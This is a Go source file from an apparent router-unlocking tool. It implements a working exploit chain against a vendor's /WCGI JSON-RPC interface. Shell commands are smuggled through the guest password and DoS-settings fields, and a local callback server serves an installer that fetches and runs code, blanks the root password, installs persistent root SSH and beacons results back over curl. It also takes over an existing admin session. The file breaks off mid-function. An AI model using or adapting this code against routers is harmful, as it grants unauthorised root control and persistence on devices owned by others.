// Package wcgi implements the stock /WCGI JSON-RPC client, command-injection
// root-SSH unlock vectors, HTTP callback server, and offline breeze patcher.
package wcgi

import (
	"archive/tar"
	"bufio"
	"bytes"
	"compress/gzip"
	"context"
	"crypto/rand"
	"crypto/tls"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"path/filepath"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"

	"jioidu/internal/logx"
	"jioidu/internal/sources"
	"jioidu/internal/sysx"
)

const (
	PasswordMax    = 32
	PasswordMin    = 8
	BannedInPW     = "|"
	GuestUserType  = "2"
	IDUSSHSvcName  = "/etc/init.d/idu-ssh"
	IDUSSHInitBody = "#!/bin/sh /etc/rc.common\nSTART=99\nSTOP=01\nstart() { dropbear -R -p 0.0.0.0:22; }\nstop()  { killall dropbear; }\nreload() { start; }\n"
	DropbearStart  = `ps w 2>/dev/null | grep -q "[d]ropbear -" || dropbear -p 0.0.0.0:22`
)

var (
	ErrUnsupportedFirmware = errors.New("unsupported stock firmware for injection")
	sysauthRe              = regexp.MustCompile(`sysauth=([^;,\s]+)`)
	releaseRe              = regexp.MustCompile(`_R(\d+(?:\.\d+)+)`)
	saltRe                 = regexp.MustCompile(`^[./0-9A-Za-z]{1,8}$`)
	pubkeyRe               = regexp.MustCompile(`^(ssh-(rsa|ed25519)|ecdsa-sha2-|sk-(ssh|ecdsa)-)`)
)

type Device struct {
	Model  string
	Vendor string
	Board  string
	Family string
	Flags  map[string]any
}

type Verdict struct {
	Model        string   `json:"model"`
	Firmware     string   `json:"firmware"`
	Vectors      []string `json:"vectors"`
	Evidence     []string `json:"evidence"`
	TestRequired bool     `json:"test_required"`
	MethodClosed bool     `json:"method_closed"`
	DosAvailable bool     `json:"dos_available"`
	DosUnknown   bool     `json:"dos_unknown"`
}

func (v Verdict) Unlockable() bool {
	return len(v.Vectors) > 0 && (v.DosAvailable || v.DosUnknown || (!v.TestRequired && !v.MethodClosed))
}

type Api struct {
	Base    string
	Host    string
	URL     string
	HTTP    *http.Client
	Token   string
	Device  *Device
	Log     *logx.Logger
	Sources *sources.Config
}

func NewApi(base string, cfg *sources.Config, log *logx.Logger) (*Api, error) {
	if base == "" && cfg != nil {
		base = cfg.Defaults.StockRouterURL
	}
	u, err := url.Parse(base)
	if err != nil || u.Host == "" {
		return nil, fmt.Errorf("invalid router URL %q", base)
	}
	jar, _ := cookiejar.New(nil)
	client := &http.Client{
		Timeout: 20 * time.Second,
		Jar:     jar,
		Transport: &http.Transport{
			TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		},
	}
	return &Api{
		Base:    strings.TrimRight(base, "/"),
		Host:    u.Hostname(),
		URL:     strings.TrimRight(base, "/") + "/WCGI",
		HTTP:    client,
		Log:     log,
		Sources: cfg,
	}, nil
}

func randomHex(nBytes int) string {
	b := make([]byte, nBytes)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

func isReplyOK(reply map[string]any) bool {
	if s, _ := reply["status"].(string); s == "OK" {
		return true
	}
	if code, _ := reply["code"].(string); strings.HasPrefix(code, "OK_") {
		return true
	}
	return false
}

func (a *Api) absorbAuthCookie(resp *http.Response) {
	raw := strings.Join(resp.Header.Values("Set-Cookie"), ", ")
	m := sysauthRe.FindStringSubmatch(raw)
	if len(m) != 2 {
		return
	}
	u, err := url.Parse(a.Base + "/")
	if err != nil {
		return
	}
	a.HTTP.Jar.SetCookies(u, []*http.Cookie{{Name: "sysauth", Value: m[1], Path: "/"}})
}

func (a *Api) Call(ctx context.Context, method string, params map[string]any) (map[string]any, error) {
	if params == nil {
		params = map[string]any{}
	}
	bodyBytes, err := json.Marshal(map[string]any{
		"id":     randomHex(4),
		"method": method,
		"params": params,
	})
	if err != nil {
		return nil, err
	}
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, a.URL, bytes.NewReader(bodyBytes))
	if err != nil {
		return nil, err
	}
	req.Header.Set("Content-Type", "application/json")
	if a.Token != "" {
		req.Header.Set("Authorization", "Bearer "+a.Token)
	}
	resp, err := a.HTTP.Do(req)
	if err != nil {
		return nil, fmt.Errorf("cannot reach router %s: %w", a.Base, err)
	}
	defer resp.Body.Close()
	a.absorbAuthCookie(resp)

	raw, err := io.ReadAll(io.LimitReader(resp.Body, 4<<20))
	if err != nil {
		return nil, err
	}
	var out map[string]any
	if err := json.Unmarshal(raw, &out); err != nil {
		snippet := string(raw)
		if len(snippet) > 120 {
			snippet = snippet[:120]
		}
		return nil, fmt.Errorf("%s: non-JSON response (%q)", method, snippet)
	}
	if a.Log != nil {
		a.Log.Debug("WCGI %s -> status=%v code=%v", method, out["status"], out["code"])
	}
	return out, nil
}

func (a *Api) Connect(ctx context.Context, user, password string, patience time.Duration) (*Device, error) {
	if a.Log != nil {
		a.Log.RegisterSecret(password)
	}
	if _, err := a.Call(ctx, "preLogin", nil); err != nil {
		return nil, err
	}

	deadline := time.Now().Add(patience)
	var post map[string]any
	var loginReply map[string]any

	for {
		reply, err := a.Call(ctx, "login", map[string]any{"username": user, "password": password})
		if err != nil {
			return nil, err
		}
		loginReply = reply
		code, _ := reply["code"].(string)
		if isReplyOK(reply) {
			break
		}
		if code == "ERR_LOGIN_DUPLICATE_ADMIN" {
			held, _ := reply["results"].(map[string]any)
			tok, _ := held["token"].(string)
			loggedID, _ := held["loggedId"].(string)
			if tok != "" && loggedID != "" {
				if a.Log != nil {
					a.Log.Info("Taking over open admin session")
				}
				a.Token = strings.SplitN(tok, "-", 2)[0]
				post, err = a.Call(ctx, "postLogin", map[string]any{
					"loggedId":   loggedID,
					"authHeader": "Bearer " + a.Token,
				})
				if err != nil {
					return nil, err
				}
				break
			}
			if time.Now().After(deadline) {
				return nil, fmt.Errorf("duplicate admin session blocked login until timeout")
			}
			time.Sleep(10 * time.Second)
			continue
		}
		if code == "ERR_LOGIN_CREDENTIALS_FAIL" {
			return nil, fmt.Errorf("router rejected credentials for %s", user)
		}
		return nil, fmt.Errorf("login failed: %s %v", code, reply["message"])
	}

	results, _ := loginReply["results"].(map[string]any)
	if a.Token == "" {
		a.Token, _ = results["token"].(string)
	}
	if strings.Contains(a.Token, "-") {
		parts := strings.SplitN(a.Token, "-", 2)
		a.Token = parts[0]
		if u, err := url.Parse(a.Base + "/"); err == nil {
			a.HTTP.Jar.SetCookies(u, []*http.Cookie{{Name: "sysauth", Value: parts[1], Path: "/"}})
		}
	}
	if a.Token == "" {
		return nil, errors.New("login succeeded without returning session token")
	}

	flags, _ := results["deviceFlags"].(map[string]any)
	model, _ := flags["DEVICE_MODEL"].(string)
	if model == "" {
		model = "unknown"
	}
	vendor, _ := flags["DEVICE_SYSTEM_NAME"].(string)
	board, _ := flags["BOARD_NAME"].(string)
	family := "unknown"
	if a.Sources != nil {
		if _, spec, ok := a.Sources.FindByAlias(model); ok {
			family = spec.ArchFamily
		}
	}
	a.Device = &Device{Model: model, Vendor: vendor, Board: board, Family: family, Flags: flags}

	if post == nil {
		var err error
		post, err = a.Call(ctx, "postLogin", nil)
		if err != nil {
			return nil, err
		}
	}
	if code, _ := post["code"].(string); code == "ERR_POSTLOGIN_FACTORY_RESET" {
		return nil, errors.New("router is factory-reset; complete Web UI setup wizard first")
	}
	if !isReplyOK(post) {
		return nil, fmt.Errorf("postLogin failed: %v %v", post["code"], post["message"])
	}
	return a.Device, nil
}

func (a *Api) Logout(ctx context.Context) {
	if a.Token == "" {
		return
	}
	_, _ = a.Call(ctx, "logout", nil)
	a.Token = ""
}

func (a *Api) Users(ctx context.Context) ([]map[string]any, error) {
	reply, err := a.Call(ctx, "getUsers", nil)
	if err != nil {
		return nil, err
	}
	if !isReplyOK(reply) {
		return nil, fmt.Errorf("getUsers failed: %v", reply["code"])
	}
	var list []any
	switch res := reply["results"].(type) {
	case []any:
		list = res
	case map[string]any:
		list, _ = res["results"].([]any)
	}
	out := make([]map[string]any, 0, len(list))
	for _, item := range list {
		if m, ok := item.(map[string]any); ok {
			out = append(out, m)
		}
	}
	return out, nil
}

func (a *Api) GuestRecord(ctx context.Context) (map[string]any, error) {
	users, err := a.Users(ctx)
	if err != nil {
		return nil, err
	}
	for _, u := range users {
		if fmt.Sprint(u["userType"]) == GuestUserType {
			return u, nil
		}
	}
	return nil, errors.New("no guest account (userType=2) present")
}

func (a *Api) SetPassword(ctx context.Context, recordID, password string) (map[string]any, error) {
	return a.Call(ctx, "changeUserPassword", map[string]any{
		"recordId":       recordID,
		"password":       password,
		"changePassword": "1",
		"userType":       GuestUserType,
	})
}

func RandomSalt() string {
	upper := "ABCDEFGHIJKLMNOPQRSTUVWXYZ"
	lower := "abcdefghijklmnopqrstuvwxyz"
	digits := "0123456789"
	pick := func(set string) byte {
		b := make([]byte, 1)
		_, _ = rand.Read(b)
		return set[int(b[0])%len(set)]
	}
	return string([]byte{pick(upper), pick(lower), pick(digits)})
}

type Injector struct {
	Salt        string
	StagingPath string
}

func NewInjector(salt, staging string) *Injector {
	if salt == "" {
		salt = RandomSalt()
	}
	if staging == "" {
		staging = "/a"
	}
	return &Injector{Salt: salt, StagingPath: staging}
}

func (i *Injector) Encode(command string) (string, error) {
	expr := strings.ReplaceAll(command, " ", "${IFS}")
	pw := fmt.Sprintf("%s$(%s)", i.Salt, expr)
	if len(pw) > PasswordMax && len(i.Salt) > 2 {
		pw = fmt.Sprintf("%s$(%s)", i.Salt[:2], expr)
	}
	if len(pw) > PasswordMax {
		return "", fmt.Errorf("payload %d chars exceeds %d-char password limit: %q", len(pw), PasswordMax, pw)
	}
	if strings.Contains(pw, BannedInPW) {
		return "", fmt.Errorf("payload contains forbidden pipe char: %q", pw)
	}
	if len(pw) < PasswordMin {
		return "", fmt.Errorf("payload shorter than %d-char minimum", PasswordMin)
	}
	return pw, nil
}

func (i *Injector) Download(address string) (string, error) {
	cmd := fmt.Sprintf("curl %s>%s", address, i.StagingPath)
	expr := strings.ReplaceAll(cmd, " ", "${IFS}")
	if len(fmt.Sprintf("%s$(%s)", i.Salt, expr)) > PasswordMax && i.StagingPath != "a" {
		i.StagingPath = "a"
		cmd = fmt.Sprintf("curl %s>a", address)
	}
	return i.Encode(cmd)
}

func (i *Injector) Execute() (string, error) {
	return i.Encode("sh " + i.StagingPath)
}

func (i *Injector) Literal(length int) string {
	const alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
	prefix := i.Salt + "!"
	var b strings.Builder
	b.WriteString(prefix)
	buf := make([]byte, max(0, length-len(prefix)))
	_, _ = rand.Read(buf)
	for _, x := range buf {
		b.WriteByte(alpha[int(x)%len(alpha)])
	}
	res := b.String()
	if len(res) > PasswordMax {
		return res[:PasswordMax]
	}
	return res
}

func DosPayload(command string) (string, error) {
	if strings.Contains(command, "\n") {
		return "", errors.New("DoS payload must be a single line")
	}
	return fmt.Sprintf("1 -j RETURN; %s ; #", command), nil
}

func ParseReleaseTuple(version string) []int {
	m := releaseRe.FindStringSubmatch(version)
	if len(m) != 2 {
		return nil
	}
	parts := strings.Split(m[1], ".")
	out := make([]int, 0, len(parts))
	for _, p := range parts {
		n, err := strconv.Atoi(p)
		if err != nil {
			return nil
		}
		out = append(out, n)
	}
	return out
}

func atLeast(release, floor []int) bool {
	width := max(len(release), len(floor))
	for i := 0; i < width; i++ {
		var r, f int
		if i < len(release) {
			r = release[i]
		}
		if i < len(floor) {
			f = floor[i]
		}
		if r != f {
			return r > f
		}
	}
	return true
}

func supportedRelease(release, cutoff []int) bool {
	if len(cutoff) == 0 {
		return false
	}
	for i := 0; i < len(cutoff); i++ {
		var r int
		if i < len(release) {
			r = release[i]
		}
		if r < cutoff[i] {
			return true
		}
		if r > cutoff[i] {
			return false
		}
	}
	for i := len(cutoff); i < len(release); i++ {
		if release[i] != 0 {
			return false
		}
	}
	return true
}

func Check(ctx context.Context, cfg *sources.Config, api *Api) Verdict {
	model := "?"
	family := "unknown"
	if api.Device != nil {
		model = api.Device.Model
		family = api.Device.Family
	}
	fwReply, err := api.Call(ctx, "getFirmwareDetails", nil)
	version := ""
	if err == nil {
		if res, ok := fwReply["results"].(map[string]any); ok {
			version, _ = res["firmwareVersion"].(string)
		}
	}
	release := ParseReleaseTuple(version)
	rule, hasRule := cfg.Compatibility[family]
	if !hasRule {
		rule = cfg.Compatibility["mediatek"]
	}

	v := Verdict{
		Model:    model,
		Firmware: version,
		Evidence: []string{fmt.Sprintf("firmware %s", fallback(version, "unknown"))},
	}

	pwName := "changeUserPassword (password-history hash)"
	switch {
	case len(release) == 0:
		v.Vectors = append(v.Vectors, pwName)
		v.Evidence = append(v.Evidence, "unrecognized version string; runtime probe required")
		v.TestRequired = true
	case len(rule.Floor) > 0 && !atLeast(release, rule.Floor):
		v.MethodClosed = true
		v.Evidence = append(v.Evidence, "release predates password-history shell-out")
	case len(rule.Fixed) > 0 && atLeast(release, rule.Fixed):
		v.MethodClosed = true
		v.Evidence = append(v.Evidence, "release uses luci.sys.user.setpasswd; password route closed")
	case len(rule.Confirmed) > 0 && !atLeast(release, rule.Confirmed):
		v.Vectors = append(v.Vectors, pwName)
		v.Evidence = append(v.Evidence, "release sits in transitional history window; runtime probe required")
		v.TestRequired = true
	case supportedRelease(release, rule.Cutoff):
		v.Vectors = append(v.Vectors, pwName)
		v.Evidence = append(v.Evidence, "release within confirmed vulnerable password-history window")
	default:
		v.Vectors = append(v.Vectors, pwName)
		v.Evidence = append(v.Evidence, "release beyond confirmed cutoff; runtime probe required")
		v.TestRequired = true
	}

	dosReply, derr := api.Call(ctx, "getDosPreventions", nil)
	if derr != nil {
		v.DosUnknown = true
		v.Evidence = append(v.Evidence, fmt.Sprintf("DoS probe error: %v", derr))
	} else if isReplyOK(dosReply) {
		v.Vectors = append(v.Vectors, "setDosPreventions (icmpControl, R3.x)")
		v.DosAvailable = true
		v.Evidence = append(v.Evidence, "getDosPreventions present -> DoS route available")
	} else {
		v.Evidence = append(v.Evidence, "DoS module absent")
	}
	return v
}

func fallback(s, def string) string {
	if s == "" {
		return def
	}
	return s
}

func callbackTarget(addr string, port int) string {
	if port <= 0 || port == 80 {
		return addr
	}
	return fmt.Sprintf("%s:%d", addr, port)
}

func CallbackAddress(host, override string) (string, error) {
	addr := override
	if addr == "" {
		conn, err := net.DialTimeout("udp4", net.JoinHostPort(host, "80"), 5*time.Second)
		if err != nil {
			return "", fmt.Errorf("determine local address reaching %s: %w", host, err)
		}
		addr = conn.LocalAddr().(*net.UDPAddr).IP.String()
		_ = conn.Close()
	}
	ip := net.ParseIP(addr)
	if ip == nil || ip.To4() == nil || ip.IsLoopback() || ip.IsUnspecified() || ip.IsMulticast() {
		return "", fmt.Errorf("callback address %q is not reachable by the router; pass --address", addr)
	}
	return addr, nil
}

func InstallerScript(address, pubkey string) string {
	var keyBlock strings.Builder
	if strings.TrimSpace(pubkey) != "" {
		q := "'" + strings.ReplaceAll(strings.TrimSpace(pubkey), "'", `'\''`) + "'"
		fmt.Fprintf(&keyBlock,
			"KEY=%s\nmkdir -p /root/.ssh /etc/dropbear\n"+
				"for f in /root/.ssh/authorized_keys /etc/dropbear/authorized_keys; do\n"+
				"    touch \"$f\"; grep -qF \"$KEY\" \"$f\" 2>/dev/null || echo \"$KEY\" >> \"$f\"; chmod 600 \"$f\"\ndone\nchmod 700 /root/.ssh\n", q)
	}
	return fmt.Sprintf(`#!/bin/sh
CB='%s'
passwd -d root
%scat > %s <<'INIT'
%sINIT
chmod +x %s
ln -sf ../init.d/idu-ssh /etc/rc.d/S99idu-ssh
ln -sf ../init.d/idu-ssh /etc/rc.d/K01idu-ssh
dropbear -R -p 0.0.0.0:22 >/dev/null 2>&1
{
    echo "id: $(id)"
    echo "key: $(wc -l < /root/.ssh/authorized_keys 2>/dev/null || echo 0) line(s)"
    echo "sshd: $(netstat -lnt 2>/dev/null | grep -c ':22')"
} | curl -s -X POST --data-binary @- "http://$CB/beacon" 2>&1
echo installed
`, address, keyBlock.String(), IDUSSHSvcName, IDUSSHInitBody, IDUSSHSvcName)
}

type CallbackServer struct {
	ln   net.Listener
	srv  *http.Server
	mu   sync.Mutex
	hits []string
}

func StartCallback(port int, document string) (*CallbackServer, error) {
	ln, err := net.Listen("tcp4", fmt.Sprintf("0.0.0.0:%d", port))
	if err != nil {
		return nil, fmt.Errorf("bind callback HTTP port %d: %w", port, err)
	}
	cb := &CallbackServer{ln: ln}
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		switch r.Method {
		case http.MethodGet:
			cb.record(fmt.Sprintf("GET %s %s", r.RemoteAddr, r.URL.Path))
			w.Header().Set("Content-Type", "text/plain")
			_, _ = io.WriteString(w, document)
		case http.MethodPost:
			body, _ := io.ReadAll(io.LimitReader(r.Body, 8192))
			cb.record(fmt.Sprintf("POST %s %s\n%s", r.RemoteAddr, r.URL.Path, string(body)))
			_, _ = io.WriteString(w, "ok")
		default:
			http.Error(w, "method not allowed", http.StatusMethodNotAllowed)
		}
	})
	cb.srv = &http.Server{Handler: mux, ReadHeaderTimeout: 10 * time.Second}
	go func() { _ = cb.srv.Serve(ln) }()
	return cb, nil
}

func (c *CallbackServer) record(msg string) {
	c.mu.Lock()
	defer c.mu.Unlock()
	c.hits = append(c.hits, msg)
}

func (c *CallbackServer) Hits() int {
	c.mu.Lock()
	defer c.mu.Unlock()
	return len(c.hits)
}

func (c *CallbackServer) LastHit() string {
	c.mu.Lock()
	defer c.mu.Unlock()
	if len(c.hits) == 0 {
		return ""
	}
	return c.hits[len(c.hits)-1]
}

func (c *CallbackServer) Close() {
	ctx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()
	_ = c.srv.Shutdown(ctx)
}

func ValidatePublicKey(path string) (string, error) {
	cand := path
	if !strings.HasSuffix(cand, ".pub") {
		if _, err := os.Stat(cand + ".pub"); err == nil {
			cand = cand + ".pub"
		}
	}
	raw, err := os.ReadFile(cand)
	if err != nil {
		return "", fmt.Errorf("read public key %s: %w", cand, err)
	}
	line := strings.TrimSpace(string(raw))
	fields := strings.Fields(line)
	if len(fields) < 2 || !pubkeyRe.MatchString(fields[0]) {
		return "", fmt.Errorf("%s does not look like an OpenSSH public key", cand)
	}
	if _, err := base64.StdEncoding.DecodeString(fields[1]); err != nil {
		return "", fmt.Errorf("invalid base64 key payload in %s: %w", cand, err)
	}
	return line, nil
}

type UnlockOptions struct {
	KeyPath         string
	Password        string
	Port            int
	Patience        time.Duration
	AddressOverride string
	Force           bool
	DryRun          bool
}

func Unlock(ctx context.Context, cfg *sources.Config, api *Api, opts UnlockOptions, log *logx.Logger) error {
	if opts.Port < 0 || opts.Port > 65535 {
		return fmt.Errorf("invalid callback port %d (expected 1..65535)", opts.Port)
	}
	if opts.Port == 0 {
		opts.Port = 80
	}
	var pubkey string
	if opts.KeyPath != "" {
		var err error
		pubkey, err = ValidatePublicKey(opts.KeyPath)
		if err != nil {
			return err
		}
		if strings.HasPrefix(pubkey, "ssh-ed25519") {
			log.Warn("Stock Dropbear 2020.81 often rejects Ed25519 keys; RSA (-t rsa) is recommended for stock unlock")
		}
	}
	if opts.DryRun {
		addr := "<auto>"
		if opts.AddressOverride != "" {
			var err error
			addr, err = CallbackAddress(api.Host, opts.AddressOverride)
			if err != nil {
				return err
			}
		} else if detected, derr := CallbackAddress(api.Host, ""); derr == nil {
			addr = detected
		}
		log.Info("[DRY-RUN] Unlock plan: router=%s callback=%s key=%s force=%t",
			api.Base, callbackTarget(addr, opts.Port), fallback(opts.KeyPath, "none"), opts.Force)
		return nil
	}
	if err := sysx.RequireTools("ssh"); err != nil {
		return err
	}
	if opts.Patience <= 0 {
		opts.Patience = 15 * time.Minute
	}

	empty := ""
	sshClient := &sysx.SSHClient{Host: api.Host, Log: log}
	if opts.KeyPath != "" {
		sshClient.KeyPath = opts.KeyPath
	} else {
		sshClient.Password = &empty
	}
	if sshClient.Alive(ctx) {
		log.OK("Root SSH is already enabled on %s", api.Host)
		return nil
	}

	if _, err := api.Connect(ctx, "admin", opts.Password, opts.Patience); err != nil {
		return err
	}
	verdict := Check(ctx, cfg, api)
	api.Logout(ctx)

	if verdict.MethodClosed && !opts.Force && !verdict.DosAvailable && !verdict.DosUnknown {
		return fmt.Errorf("%w: no injection routes available; use `breeze` or UART (%s)", ErrUnsupportedFirmware, cfg.Defaults.BreezeGuidePath)
	}

	addr, err := CallbackAddress(api.Host, opts.AddressOverride)
	if err != nil {
		return err
	}
	cbTarget := callbackTarget(addr, opts.Port)
	script := InstallerScript(cbTarget, pubkey)
	beacon, err := StartCallback(opts.Port, script)
	if err != nil {
		return err
	}
	defer beacon.Close()
	log.Info("Callback HTTP server listening at http://%s/", cbTarget)

	runPasswordVector := func() error {
		guest, err := api.GuestRecord(ctx)
		if err != nil {
			return err
		}
		recID := fmt.Sprint(guest["recordId"])
		before, _ := guest["passwdHistory"].(string)
		inj := NewInjector("", cfg.Defaults.StagingPath)
		reply, err := api.SetPassword(ctx, recID, inj.Literal(16))
		if err != nil || !isReplyOK(reply) {
			return fmt.Errorf("history probe failed: %v %v", err, reply)
		}
		guest, err = api.GuestRecord(ctx)
		if err != nil {
			return err
		}
		after, _ := guest["passwdHistory"].(string)
		if after == "" || after == before {
			if !opts.Force {
				return fmt.Errorf("%w: passwdHistory did not advance", ErrUnsupportedFirmware)
			}
			log.Warn("passwdHistory did not advance; continuing due to --force")
		}
		pl := NewInjector("", cfg.Defaults.StagingPath)
		dl, err := pl.Download(cbTarget)
		if err != nil {
			return err
		}
		ex, err := pl.Execute()
		if err != nil {
			return err
		}
		for _, p := range []string{dl, ex} {
			r, perr := api.SetPassword(ctx, recID, p)
			if perr != nil || !isReplyOK(r) {
				return fmt.Errorf("payload rejected: %v %v", perr, r)
			}
			time.Sleep(3 * time.Second)
		}
		return nil
	}

	runDosVector := func() error {
		reply, err := api.Call(ctx, "getDosPreventions", nil)
		if err != nil || !isReplyOK(reply) {
			return fmt.Errorf("getDosPreventions failed: %v", err)
		}
		before, _ := reply["results"].(map[string]any)
		payload, err := DosPayload(fmt.Sprintf("curl -s %s>%s; sh %s", cbTarget, cfg.Defaults.StagingPath, cfg.Defaults.StagingPath))
		if err != nil {
			return err
		}
		restore := map[string]any{"icmpControlStatus": "0"}
		for _, item := range [][3]string{
			{"synPacketStatus", "synPackets", "128"},
			{"udpConnectionStatus", "udpConnection", "64"},
			{"icmpPingStatus", "icmpPing", "20"},
			{"icmpControlStatus", "icmpControl", "20"},
		} {
			if fmt.Sprint(before[item[0]]) == "1" {
				restore[item[0]] = "1"
				if v, ok := before[item[1]]; ok {
					restore[item[1]] = v
				} else {
					restore[item[1]] = item[2]
				}
			}
		}
		defer func() {
			rctx, cancel := context.WithTimeout(context.Background(), 10*time.Second)
			defer cancel()
			if r, rerr := api.Call(rctx, "setDosPreventions", restore); rerr != nil || !isReplyOK(r) {
				log.Warn("Could not restore DoS settings (%v); verify Web UI settings", rerr)
			}
		}()
		res, err := api.Call(ctx, "setDosPreventions", map[string]any{
			"icmpControlStatus": "1",
			"icmpControl":       payload,
		})
		if err != nil || !isReplyOK(res) {
			return fmt.Errorf("setDosPreventions failed: %v %v", err, res)
		}
		return nil
	}

	var methods []struct {
		name string
		fn   func() error
	}
	if !verdict.MethodClosed || opts.Force {
		methods = append(methods, struct {
			name string
			fn   func() error
		}{"changeUserPassword", runPasswordVector})
	}
	if verdict.DosAvailable || verdict.DosUnknown {
		methods = append(methods, struct {
			name string
			fn   func() error
		}{"setDosPreventions", runDosVector})
	}

	for idx, m := range methods {
		seen := beacon.Hits()
		log.Step("Unlock Method %d/%d: %s", idx+1, len(methods), m.name)
		if _, err := api.Connect(ctx, "admin", opts.Password, opts.Patience); err != nil {
			return err
		}
		mErr := m.fn()
		api.Logout(ctx)
		if mErr != nil {
			if errors.Is(mErr, ErrUnsupportedFirmware) && idx+1 < len(methods) {
				log.Info("%s unavailable (%v); trying next vector", m.name, mErr)
				continue
			}
			if !sshClient.Alive(ctx) {
				if idx+1 < len(methods) {
					continue
				}
				return mErr
			}
		}
		if wErr := sshClient.Wait(ctx, 60*time.Second, "root@"+api.Host); wErr != nil {
			if beacon.Hits() > seen {
				return fmt.Errorf("installer ran (%s) but Dropbear did not come up on port 22", beacon.LastHit())
			}
			if !verdict.MethodClosed || opts.Force {
				log.Warn("Callback missed on port %d; checking direct payload fallback", opts.Port)
				if directErr := tryDirectUnlock(ctx, api, opts, cfg, sshClient, pubkey, log); directErr != nil {
					log.Debug("Direct unlock fallback failed: %v", directErr)
					continue
				}
			} else {
				continue
			}
		}
		_, _ = sshClient.Run(ctx, fmt.Sprintf("rm -f %q a /a", cfg.Defaults.StagingPath))
		log.OK("Root SSH enabled and persistent (/etc/rc.d/S99idu-ssh)")
		return nil
	}
	return errors.New("unlock attempts did not enable root SSH")
}

func tryDirectUnlock(ctx context.Context, api *Api, opts UnlockOptions, cfg *sources.Config, finalSSH *sysx.SSHClient, pubkey string, log *logx.Logger) error {
	if _, err := api.Connect(ctx, "admin", opts.Password, opts.Patience); err != nil {
		return err
	}
	defer api.Logout(ctx)
	guest, err := api.GuestRecord(ctx)
	if err != nil {
		return err
	}
	recID := fmt.Sprint(guest["recordId"])
	p1, err := NewInjector("", cfg.Defaults.StagingPath).Encode("passwd -d root")
	if err != nil {
		return err
	}
	p2, err := NewInjector("", cfg.Defaults.StagingPath).Encode("dropbear -R -p 22")
	if err != nil {
		return err
	}
	if r, err := api.SetPassword(ctx, recID, p1); err != nil || !isReplyOK(r) {
		return fmt.Errorf("direct unlock passwd stage failed: %v %v", err, r)
	}
	time.Sleep(time.Second)
	if r, err := api.SetPassword(ctx, recID, p2); err != nil || !isReplyOK(r) {
		return fmt.Errorf("direct unlock dropbear stage failed: %v %v", err, r)
	}

	empty := ""
	bootSSH := &sysx.SSHClient{Host: api.Host, Password: &empty, Log: log}
	if err := bootSSH.Wait(ctx, 20*time.Second, "direct dropbear"); err != nil {
		return err
	}
	cmd := fmt.Sprintf("passwd -d root; cat > %s <<'INIT'\n%sINIT\nchmod +x %s; ln -sf ../init.d/idu-ssh /etc/rc.d/S99idu-ssh; ln -sf ../init.d/idu-ssh /etc/rc.d/K01idu-ssh",
		IDUSSHSvcName, IDUSSHInitBody, IDUSSHSvcName)
	if pubkey != "" {
		q := "'" + strings.ReplaceAll(pubkey, "'", `'\''`) + "'"
		cmd += fmt.Sprintf("; mkdir -p /root/.ssh /etc/dropbear; printf '%%s\\n' %s >> /root/.ssh/authorized_keys; printf '%%s\\n' %s >> /etc/dropbear/authorized_keys; chmod 600 /root/.ssh/authorized_keys /etc/dropbear/authorized_keys; chmod 700 /root/.ssh", q, q)
	}
	if _, err := bootSSH.Run(ctx, cmd); err != nil {
		return err
	}
	if opts.KeyPath != "" && !finalSSH.Alive(ctx) {
		return errors.New("key authentication failed after persistence install")
	}
	return nil
}

type BreezeOptions struct {
	Source       string
	Out          string
	RootPassword string
	KeyPath      string
	Salt         string
	Force        bool
	DryRun       bool
}

func opensslCrypt(ctx context.Context, log *logx.Logger, decrypt bool, key, src, dst string) error {
	flag := "-e"
	if decrypt {
		flag = "-d"
	}
	log.RegisterSecret(key)
	res, err := sysx.RunCmdEnv(ctx, log, map[string]string{"JIOIDU_OPENSSL_KEY": key},
		"openssl", "enc", "-pbkdf2", flag, "-aes256", "-pass", "env:JIOIDU_OPENSSL_KEY", "-in", src, "-out", dst)
	if err != nil {
		return fmt.Errorf("openssl enc (%s) failed: %s", flag, strings.TrimSpace(res.Stderr))
	}
	return nil
}

func safeExtractTarGz(srcGz, destRoot string) error {
	f, err := os.Open(srcGz)
	if err != nil {
		return err
	}
	defer f.Close()
	gr, err := gzip.NewReader(f)
	if err != nil {
		return fmt.Errorf("invalid gzip backup: %w", err)
	}
	defer gr.Close()

	base, err := filepath.EvalSymlinks(destRoot)
	if err != nil {
		base = filepath.Clean(destRoot)
	}
	symlinks := map[string]bool{}
	tr := tar.NewReader(gr)
	for {
		hdr, err := tr.Next()
		if errors.Is(err, io.EOF) {
			break
		}
		if err != nil {
			return fmt.Errorf("corrupt tar stream: %w", err)
		}
		bname := filepath.Base(hdr.Name)
		if strings.HasPrefix(bname, "._") || bname == ".DS_Store" {
			continue
		}
		clean := filepath.Clean(strings.ReplaceAll(hdr.Name, `\`, "/"))
		if clean == "." {
			continue
		}
		if strings.HasPrefix(clean, "..") || filepath.IsAbs(clean) {
			return fmt.Errorf("unsafe path in archive: %s", hdr.Name)
		}
		for parent := filepath.Dir(clean); parent != "." && parent != ""; parent = filepath.Dir(parent) {
			if symlinks[parent] {
				return fmt.Errorf("archive writes through symlink %s: %s", parent, hdr.Name)
			}
		}
		target := filepath.Join(base, clean)
		if target != base && !strings.HasPrefix(target, base+string(filepath.Separator)) {
			return fmt.Errorf("archive entry escapes destination: %s", hdr.Name)
		}

		switch hdr.Typeflag {
		case tar.TypeDir:
			if err := os.MkdirAll(target, 0o755); err != nil {
				return err
			}
		case tar.TypeSymlink:
			symlinks[clean] = true
			if err := os.MkdirAll(filepath.Dir(target), 0o755); err != nil {
				return err
			}
			_ = os.Remove(target)
			if err := os.Symlink(hdr.Linkname, target); err != nil {
				return err
			}
		case tar.TypeReg, tar.TypeRegA:
			if err := os.MkdirAll(filepath.Dir(target), 0o755); err != nil {
				return err
			}
			mode := os.FileMode(hdr.Mode & 0o777)
			if mode == 0 {
				mode = 0o644
			}
			out, err := os.OpenFile(target, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, mode)
			if err != nil {
				return err
			}
			_, cpErr := io.Copy(out, tr)
			_ = out.Close()
			if cpErr != nil {
				return cpErr
			}
		}
	}
